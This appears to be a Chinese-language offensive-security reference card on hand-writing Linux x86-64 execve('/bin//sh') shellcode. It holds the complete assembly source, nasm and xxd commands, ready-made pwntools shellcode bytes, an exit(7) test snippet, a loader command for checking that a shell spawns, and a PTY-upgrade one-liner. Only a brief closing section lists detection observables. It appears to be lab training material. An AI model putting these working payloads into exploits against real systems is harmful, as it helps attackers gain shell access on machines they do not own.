# Linux 执行型 shellcode（R-SHC-12）

- 服务：Linux x86-64 execve shellcode（本地加载执行） ｜ 端口：— ｜ 动作：编写、汇编并验证 execve('/bin//sh') 与 exit(7) 片段 ｜ 工具：`nasm`、`xxd`、`pwntools`、`gcc`（RX/RWX 加载器） ｜ 适用系统与版本：Linux x86-64；nasm 2.1x、pwntools 4.x、gcc 13.x（Kali Rolling） ｜ 前提：加载器可把 shellcode 放入可执行内存页并跳转；普通 execve 片段用 RX 页即可 ｜ 占位符：`<SHELLCODE_FILE>`、`<PID>` ｜ 证据状态：靶场实测

## execve('/bin//sh') 的 x86-64 写法

```asm
; ex.asm：xor 清零 → 压字符串 → 取地址 → 系统调用 59
BITS 64
global _start
section .text
_start:
    xor  rsi, rsi
    push rsi
    mov  rbx, 0x68732f2f6e69622f
    push rbx
    push rsp
    pop  rdi
    xor  rdx, rdx
    xor  eax, eax
    mov  al, 59
    syscall
```
条件：目标为 x86-64 Linux、需要手写 execve('/bin//sh') 片段时使用；保存为 `ex.asm` 后交给 nasm 汇编。
作用：`xor rsi,rsi` 借压栈产生字符串结尾的 NUL，`mov rbx,0x68732f2f6e69622f` 压入小端序的 `/bin//sh`，`push rsp; pop rdi` 取串地址；`rdx` 置 0，`eax` 清零后置 59（execve 系统调用号）再 `syscall`。

`nasm -f bin -o sc_nasm.bin ex.asm`
条件：已把上面的汇编源码保存为 `ex.asm`，需要生成裸机器码时使用。
作用：`-f bin` 输出不带头的纯二进制，`-o` 指定输出文件。

`xxd sc_nasm.bin`
条件：生成二进制后核对字节序列与指令编码时使用。
作用：十六进制与 ASCII 并列显示；输出首行形如 `00000000: 4831 f656 48bb 2f62 696e 2f2f 7368 5354  H1.VH./bin//shST`，末行以 `0f05`（`syscall`）结束。

判读：`eax` 必须先清零再 `mov al, 59`；若直接 `mov al, 59`，寄存器高位的残留值会让系统调用号变成别的值（见 [失败排查.md](失败排查.md)）。

## pwntools 的等价生成

`asm(shellcraft.sh())` 在 amd64/linux 上下文下生成的 execve 片段形如 `6a6848b82f62696e2f2f2f73504889e768726901018134240101010131f6566a085e4801e6564889e631d26a3b580f05`（长度随 pwntools 版本略有差异），指令序列与手写版不同但效果同为 execve('/bin//sh')；生成命令见 [生成与提取.md](生成与提取.md)。

## exit 收尾片段

`exit(7)` 片段机器码为 `31ff 40b7 07 31c0 b03c 0f05`，等价指令 `xor edi,edi; mov dil,7; xor eax,eax; mov al,60; syscall`；由加载器执行时进程退出码为 7（`rc=7`）。判读：退出码 7 证明 `exit` 生效；用于“只验证执行、不产生交互”的测试。

## 运行验证

`( echo 'echo SHELLCODE_OK; exit'; sleep 1 ) | ./loader <SHELLCODE_FILE>`
条件：已有 RX 加载器 `./loader`（把文件映射为可读可执行页后跳转），用于验证 execve 片段能启动 shell 时使用。
作用：管道把 `echo SHELLCODE_OK; exit` 喂给 shellcode 启动的 `/bin//sh` 作为 stdin，`sleep 1` 给 shell 留出启动时间；输出 `SHELLCODE_OK` 且加载器 `rc=0` 即成功。

## 预期输出与失败分支

- execve 成功：加载器返回 `SHELLCODE_OK`、`rc=0`；`exit(7)` 片段返回 `rc=7`。
- `Segmentation fault` 但字节正确：加载页权限问题（自修改代码需可写）或寄存器高位未清。
- execve 成功但 stdin 没接上：改用带 TTY 的会话（如 `python3 -c "import pty; pty.spawn('/bin/sh')"` 升级），或直接把命令通过管道喂入。

## 对应检测观测

- 可执行匿名内存页、`execve` 的进程树事件（父进程为加载器而非交互 shell）、`/proc/<PID>/maps` 中的无文件映射。

## 来源与许可

- 项目自行补写，MIT 许可；命令在 Kali Rolling 2026.3 的 nasm、pwntools、gcc 环境靶场实测；pwntools MIT、nasm BSD-2-Clause、GCC GPLv3。
